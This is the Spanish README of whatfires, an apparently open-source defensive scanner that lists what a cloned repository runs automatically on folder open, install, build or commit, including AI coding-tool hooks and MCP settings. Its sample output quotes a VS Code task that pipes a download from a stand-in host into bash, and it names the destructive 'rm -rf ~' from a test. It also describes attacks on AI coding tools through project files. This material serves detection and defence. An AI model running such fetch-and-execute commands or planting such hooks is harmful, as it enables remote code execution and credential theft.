# whatfires

[English](../README.md) · **Español**

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![Salida de whatfires en el repositorio de demostración](demo.svg)

Te han enviado una «prueba de programación» de un reclutador, o has clonado un proyecto de un tutorial. Antes de pulsar
*Confiar* en VS Code, ejecutar `npm install` o iniciar un agente de programación con IA en la carpeta, ejecuta:

```bash
pipx install whatfires
whatfires .
```

Desde un clon, sin instalar: `python3 /path/to/whatfires/whatfires some-folder`. No uses `python3 -m whatfires` dentro de una
carpeta en la que no confías: con `-m`, Python mismo busca antes en esa carpeta módulos como `types.py`, y los ejecuta.

Recorre [los lugares que conoce](WHAT-IT-CHECKS.md) donde una carpeta puede traer código que se ejecuta solo, y enumera lo que encuentra,
**agrupado por cuándo se activa**: cuando *abres* la carpeta, cuando *instalas* dependencias, cuando *compilas/pruebas*, cuando haces *commit*.
Solo lee archivos. Nunca ejecuta, importa ni evalúa nada de la carpeta.

- Python 3.10+, solo biblioteca estándar, sin red, funciona sin conexión.
- Código de salida para scripts: `whatfires . --fail-on high` devuelve 1 si se encuentra algo alto.
- `whatfires . --format markdown` para issues y chats de GitHub. Revisa rutas y fragmentos antes de compartir.
- `--json` (o `--format json`) para herramientas. El texto es el formato predeterminado.
- `--min medium` oculta las entradas de menor gravedad en texto y Markdown. Los totales siguen contando todos los hallazgos.

## Por qué existe esto

Abrir una carpeta ya no es un acto seguro:

- **Entrevistas de trabajo falsas.** El análisis de Trend Micro de la campaña de entrevistas falsas «Void Dokkaebi» (publicado en abril de 2026) contó 750+
  repositorios infectados y 500+ archivos de tareas maliciosos de VS Code que se ejecutan al abrir la carpeta
  ([Trend Micro](https://www.trendmicro.com/en_us/research/26/d/void-dokkaebi-uses-fake-job-interview-lure-to-spread-malware-via-code-repositories.html)).
  Las cargas útiles a veces estaban ocultas dentro de archivos falsos de fuentes e imágenes.
- **Herramientas de programación con IA.** Check Point Research mostró que los archivos de proyecto de un repositorio clonado (hooks de `.claude/settings.json`,
  servidores de `.mcp.json`, una anulación de `ANTHROPIC_BASE_URL`) podían ejecutar comandos o filtrar una clave de API cuando alguien abría la carpeta
  en Claude Code (CVE-2025-59536 y CVE-2026-21852, además de un aviso sobre hooks; consulta
  [su análisis](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files/)).
  Esto ya está corregido, pero «la configuración del repositorio es de confianza» es un patrón que comparten todos los editores y agentes.
- Además de los clásicos de siempre: `postinstall` de npm, `setup.py`, hooks de git, devcontainers.

`whatfires` mira *la carpeta que acabas de clonar* y responde una pregunta con palabras sencillas: **qué se ejecuta, ¿y cuándo?**
Más contexto y cómo se eligió la idea: [EVIDENCE.md](EVIDENCE.md).

## Qué aspecto tiene

Salida (abreviada) en el inofensivo repositorio de demostración de [`examples/fake-interview-repo`](../examples/fake-interview-repo)
(todas las URL allí son `.invalid` o una IP de documentación, y nada de ahí se ejecuta nunca):

```text
Runs when you OPEN the folder in an editor or AI coding tool
  HIGH   VS Code task "setup-environment" runs automatically on folder open
         .vscode/tasks.json:8
         VS Code starts it once you trust the folder; versions from 2026 on ask one more time,
         until you say Allow once; downloads from the network and pipes it straight into an
         interpreter
         > curl -s https://paste.example.invalid/raw/abc123 | bash
  HIGH   project settings set ANTHROPIC_BASE_URL
  HIGH   enableAllProjectMcpServers is true
  MEDIUM Claude Code hook on SessionStart

Runs when you INSTALL dependencies (npm/pip/yarn ...)
  HIGH   npm script "postinstall" runs during npm install
         runs scripts/setup.js; scripts/setup.js: reads credential, browser or crypto-wallet locations; ...
```

Sigue `node setup.js`, `npm run x` y `cd dir && node y` hasta los archivos incluidos en el repositorio, y nombra lo que reconoce allí, como una descarga o la lectura de tus claves SSH.
De los archivos que esos scripts cargan con `require`, `import` o `source`, hasta dos pasos, solo notifica lo que es high.

## Qué comprueba

Tareas y ajustes de VS Code, scripts de npm y Composer, dependencias de git (también en `overrides` y `resolutions`), `.npmrc`/`.yarnrc.yml`, devcontainers, eventos de
compilación de proyectos .NET, ajustes y hooks de Claude Code, Cursor y Gemini CLI, configuraciones MCP (también VS Code y Codex), archivos de instrucciones para IA (Unicode invisible,
comentarios ocultos), `.envrc`, hooks de mise, `setup.py`, archivos `.pth`, anulaciones del índice de pip, pre-commit/Husky,
configuraciones de Cargo, archivos Dockerfile y Compose, `.gitmodules`, archivos falsos de fuentes/imágenes que en realidad son texto, código oculto tras largas series de espacios o en caracteres invisibles,
y hooks activos u opciones de ejecución dentro de una carpeta `.git` copiada.
Lista completa con gravedades: [WHAT-IT-CHECKS.md](WHAT-IT-CHECKS.md).

## ¿Cuánto ruido hace?

Versión 0.4.0 sobre el commit más nuevo de 764 repositorios de código abierto, 2 de enero de 2027. Los primeros 474 son populares, los elegí a mano y con ellos corregí las reglas,
así que esa columna sale mejor de lo que debería. Los demás vinieron después:

| hallazgo más grave | 474 populares, usados para ajustar | otros 90 populares | 100 populares, elegidos por búsqueda | 100 pequeños (20 a 300 estrellas) |
|---|---|---|---|---|
| **high** | 20 (4%) | 2 (2%) | 3 | 2 |
| **medium** | 140 (30%) | 37 (41%) | 18 | 24 |
| info o nada | 314 (66%) | 51 (57%) | 79 | 74 |

De los 37 hallazgos high, uno es una afirmación falsa: una prueba comprueba que `rm -rf ~` se rechaza, y whatfires lo toma por un comando. Otros dos eran falsos en una primera
ejecución y están corregidos. Los demás son correctos e inofensivos: contenedores con todos los privilegios, devcontainers que descargan y ejecutan un instalador, pruebas que inician
PowerShell codificado. Medium significa que vale la pena mirarlo: un Dockerfile con `curl ... | sh`, dependencias de git, hooks de Claude Code, servidores MCP, workflows arriesgados.
Un análisis tardó 0,19 segundos (mediana) y 6,5 como máximo.
[NOISE-SAMPLE.md](NOISE-SAMPLE.md) tiene la lista y el método. Desde un clon de este repositorio, `python3 tools/sample_run.py <your clones>` lo mide en los tuyos.

No dice nada sobre cuánto malware real detecta: no descargué ninguno. Las pruebas usan archivos sintéticos
creados a partir de las *técnicas* de informes públicos, además de pruebas con entradas hostiles (archivos enormes, enlaces simbólicos, códigos de escape, JSON incorrecto).
Si tienes una muestra segura o un informe con contenidos de archivos, un issue o un PR es muy bienvenido.

## ¿Existe ya algo así?

En parte. [preflight](https://github.com/howardhsieh/preflight) es el más parecido y un poco más antiguo. También sigue un comando hasta los scripts que inicia, publica
sus propias cifras de falsas alarmas y conoce lugares que whatfires no: JetBrains, Zed, Gradle y Maven, Nix. Prueba los dos.
[repo-trust-scan](https://github.com/Uky0Yang/repo-trust-scan) y [clone-guard](https://github.com/SaqibInTech/vscode-clone-guard) también revisan un repositorio antes de abrirlo.
[GuardDog](https://github.com/DataDog/guarddog) busca malware en paquetes y también puede analizar una carpeta.

Lo que tiene whatfires: una lista ordenada por cuándo se ejecuta cada cosa, comprobaciones de `.git/config`, `.npmrc` y workflows `pull_request_target`, y
[una lista de lo que no ve](WHAT-IT-CHECKS.md#not-covered-yet).

## Límites (léelos, por favor)

- Esto es una **lista de comprobación, no un antivirus**. Un resultado limpio no hace que el código sea seguro; significa que nada en los lugares conocidos de
  ejecución automática parecía incorrecto. El JavaScript ofuscado dentro de archivos fuente normales está en su mayoría fuera de alcance.
- Un `curl ... | sh` dentro de un script de instalación normal es común, así que los scripts que debes ejecutar a mano solo se notifican
  cuando parecen estar ocultando o robando algo, no solo descargando.
- Los comandos normales de `build`, `test` y `make` no se muestran, solo los arriesgados. Se saltan carpetas como `node_modules`, `vendor` y `dist`, salvo que un comando automático inicie un archivo que esté en una de ellas.
- No mira lockfiles, Ruby, Xcode, JetBrains, Vim, Emacs, Nix, archivos de `just` o lefthook, Gradle ni Maven. En los Dockerfile busca descargas que se ejecutan en el acto y `ADD` desde una URL; en los archivos Compose, solo `privileged: true`.
- El código desconocido pertenece a una VM o un contenedor, diga lo que diga esta herramienta.

## Úsalo antes de confiar en una carpeta

```bash
git clone https://example.com/some/repo.git
whatfires repo
```

Clonar por sí solo no ejecuta el código del repositorio. Lee primero el informe y solo después abre la carpeta en un editor.

Como comprobación previa en CI para tu propio repositorio: `whatfires . --fail-on high` (alrededor de un tercio de los repositorios anteriores tiene un medium, así que empieza con high).

Para silenciar hallazgos que ya conoces, enuméralos en un archivo `.whatfires-ignore` en la raíz del repositorio, uno `rule:path` por línea,
y añade `--use-ignore-file`:

```text
# our own setup script, reviewed
npm-lifecycle:package.json
```

`--json` muestra la regla y la ruta de cada hallazgo. Una entrada cubre todos los hallazgos de esa regla en ese archivo, también los nuevos, así que mantén la lista corta.
El informe siempre dice cuántos hallazgos se ignoraron y qué entradas no coinciden con nada. Sin el flag, el archivo no se usa,
porque un repositorio en el que no confías podría incluir uno para ocultar cosas.
Lo mismo se aplica a CI en pull requests de desconocidos: el pull request puede editar el archivo de ignorados, así que revisa los cambios en él.

## Desarrollo

```bash
python3 -m unittest discover -s tests -v
python3 tools/render_svg.py examples/fake-interview-repo docs/demo.svg   # regenerate the picture
```

Consulta [CONTRIBUTING.md](../CONTRIBUTING.md). Los nuevos detectores son la mejor contribución, y los de
los [good first issues](https://github.com/Capacitator/whatfires/issues?q=is%3Aissue+is%3Aopen+label%3A%22good+first+issue%22) son un buen lugar para empezar.

Licencia MIT.
